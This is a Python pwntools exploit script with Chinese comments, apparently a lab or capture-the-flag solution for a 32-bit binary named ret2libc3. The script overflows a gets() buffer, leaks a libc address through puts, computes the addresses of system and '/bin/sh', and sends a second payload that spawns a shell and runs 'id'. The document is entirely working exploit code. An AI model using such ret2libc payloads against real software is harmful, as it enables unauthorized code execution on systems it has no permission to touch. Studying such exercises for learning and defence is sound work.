#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
实验 2A - 06 ret2libc3
思路：程序没有 system 也没有 "/bin/sh"，先利用 puts 泄露 __libc_start_main@got
      得到 libc 基址，再计算 system 与 "/bin/sh" 的地址，二次返回 main 后 get shell。
注意：32 位 ld-2.23 与当前系统不兼容会 core，直接用系统 /lib32/libc.so.6 (2.39) 算偏移。
偏移：第一段覆盖返回地址需 0x70；第一段通过 ret 回到 main（而非 call），栈帧少压入 4 字节
      返回地址，故第二段覆盖返回地址只需 0x68（gdb 在 leave 处实测 [ebp+4] 确认）。
"""
from pwn import *

context(arch='i386', os='linux', log_level='info')

elf  = ELF('./ret2libc3')
libc = ELF('/lib32/libc.so.6')      # 系统 32 位 libc，与二进制运行时加载的一致

offset1  = 0x70                      # 第一段：gets 溢出到返回地址的偏移
offset2  = 0x68                      # 第二段：ret 回 main 后栈帧少 4 字节
puts_plt = elf.plt['puts']
main     = elf.sym['main']
lsm_got  = elf.got['__libc_start_main']

io = process('./ret2libc3')
io.recvuntil(b'!?')

# ---------- 第一段：puts(__libc_start_main@got) 泄露 libc ----------
payload1 = b'A' * offset1
payload1 += p32(puts_plt) + p32(main) + p32(lsm_got)
io.sendline(payload1)

data = io.recvuntil(b'!?')          # 收到：泄露的4字节 + 换行 + 重新打印的 banner
leak = u32(data[:4].ljust(4, b'\x00'))
log.info('leak __libc_start_main = %#x', leak)

libc_base = leak - libc.sym['__libc_start_main']
log.info('libc base = %#x', libc_base)
system = libc_base + libc.sym['system']
binsh  = libc_base + next(libc.search(b'/bin/sh'))
log.info('system = %#x, /bin/sh = %#x', system, binsh)

# ---------- 第二段：system("/bin/sh") ----------
payload2 = b'A' * offset2
payload2 += p32(system) + p32(0xdeadbeef) + p32(binsh)
io.sendline(payload2)

io.sendline(b'id')
io.sendline(b'echo ===PWNED_ret2libc3===')
print(io.recvall(timeout=8).decode('latin-1', errors='replace'))
